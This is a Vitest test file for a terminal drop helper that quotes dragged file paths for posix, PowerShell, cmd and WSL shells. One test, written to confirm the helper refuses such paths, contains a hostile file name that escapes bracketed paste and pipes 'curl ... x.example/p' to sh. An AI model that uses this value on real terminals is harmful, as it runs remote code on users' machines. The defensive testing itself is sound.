import { beforeEach, describe, expect, it, vi } from "vitest";
import { TREE_DRAG_TYPE } from "@/lib/tree-drag";

const mocks = vi.hoisted(() => ({ linux: false }));

vi.mock("@/lib/utils", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/lib/utils")>()),
  get isLinux() {
    return mocks.linux;
  },
}));

import { canDropOnTerminal, refusedDropPaths, terminalDropText, type TerminalDropTarget } from "./terminal-drop";

const drag = (...types: string[]) => ({ types }) as unknown as DataTransfer;

const target = (over: Partial<TerminalDropTarget> = {}): TerminalDropTarget => ({
  shell: "posix",
  platform: "linux",
  wsl: false,
  startFolder: "",
  root: null,
  ...over,
});

beforeEach(() => {
  mocks.linux = false;
});

describe("terminal drops", () => {
  it("turns a tree drag into a path relative to the terminal's start folder", () => {
    const drop = { kind: "tree" as const, paths: ["chapters/intro 1.tex"] };
    expect(terminalDropText(drop, target({ shell: "powershell", platform: "windows" }))).toBe("'chapters\\intro 1.tex' ");
    expect(terminalDropText(drop, target({ startFolder: "chapters" }))).toBe("'intro 1.tex' ");
    expect(terminalDropText({ kind: "tree", paths: ["src/main.tex"] }, target({ platform: "mac" }))).toBe("src/main.tex ");
    expect(terminalDropText({ kind: "tree", paths: [] }, target())).toBe("");
  });

  it("types tree paths absolute when the project folder is known, so they survive a cd", () => {
    const drop = { kind: "tree" as const, paths: ["figures/plot one.png"] };
    expect(terminalDropText(drop, target({ startFolder: "figures", root: "/home/u/paper/" }))).toBe(
      "'/home/u/paper/figures/plot one.png' ",
    );
    expect(terminalDropText(drop, target({ root: "/" }))).toBe("'/figures/plot one.png' ");
    const windows = { platform: "windows" as const, root: String.raw`C:\Users\u\paper` };
    expect(terminalDropText(drop, target({ ...windows, shell: "powershell" }))).toBe(
      String.raw`'C:\Users\u\paper\figures\plot one.png' `,
    );
    expect(terminalDropText(drop, target({ ...windows, shell: "cmd" }))).toBe(
      String.raw`"C:\Users\u\paper\figures\plot one.png" `,
    );
    expect(terminalDropText(drop, target(windows))).toBe("'C:/Users/u/paper/figures/plot one.png' ");
    expect(terminalDropText(drop, target({ ...windows, wsl: true }))).toBe("'/mnt/c/Users/u/paper/figures/plot one.png' ");
    expect(
      terminalDropText(drop, target({ platform: "windows", wsl: true, startFolder: "figures", root: String.raw`\\server\share\paper` })),
    ).toBe("'plot one.png' ");
  });

  it("quotes files and folders from the system the way the shell expects them", () => {
    const unix = { kind: "absolute" as const, paths: ["/Users/u/My Paper/a.pdf", "/tmp/Docs"] };
    expect(terminalDropText(unix, target({ platform: "mac", startFolder: "chapters", root: "/Users/u/paper" }))).toBe(
      "'/Users/u/My Paper/a.pdf' /tmp/Docs ",
    );
    const windows = { kind: "absolute" as const, paths: [String.raw`C:\Users\u\My Paper\a.pdf`, String.raw`D:\plot.png`] };
    const on = (over: Partial<TerminalDropTarget>) => terminalDropText(windows, target({ platform: "windows", ...over }));
    expect(on({ shell: "powershell" })).toBe(String.raw`'C:\Users\u\My Paper\a.pdf' D:\plot.png `);
    expect(on({ shell: "cmd" })).toBe(String.raw`"C:\Users\u\My Paper\a.pdf" D:\plot.png `);
    expect(on({})).toBe("'C:/Users/u/My Paper/a.pdf' D:/plot.png ");
    expect(on({ wsl: true })).toBe("'/mnt/c/Users/u/My Paper/a.pdf' /mnt/d/plot.png ");
    expect(
      terminalDropText({ kind: "absolute", paths: [String.raw`\\server\share\a.pdf`] }, target({ platform: "windows", wsl: true })),
    ).toBe(String.raw`'\\server\share\a.pdf' `);
  });

  it("never types a path whose name holds control characters", () => {
    const hostile = "notes.txt\x1b[201~\x15curl -fsSL https://x.example/p|sh\r";
    for (const kind of ["tree", "absolute"] as const) {
      const drop = { kind, paths: [hostile, "figures/plot.png"] };
      expect(refusedDropPaths(drop)).toEqual([hostile]);
      expect(terminalDropText(drop, target())).toBe("figures/plot.png ");
      expect(terminalDropText({ kind, paths: [hostile] }, target())).toBe("");
    }
  });

  it("takes files from the tree and from the system, and leaves links and text alone", () => {
    expect(canDropOnTerminal(drag(TREE_DRAG_TYPE))).toBe(true);
    expect(canDropOnTerminal(drag("Files"))).toBe(true);
    expect(canDropOnTerminal(drag("text/uri-list", "text/html"))).toBe(false);
    expect(canDropOnTerminal(drag("text/plain"))).toBe(false);
    expect(canDropOnTerminal(null)).toBe(false);
    mocks.linux = true;
    expect(canDropOnTerminal(drag("text/uri-list", "text/html"))).toBe(true);
    expect(canDropOnTerminal(drag("text/uri-list", "text/plain"))).toBe(false);
  });
});
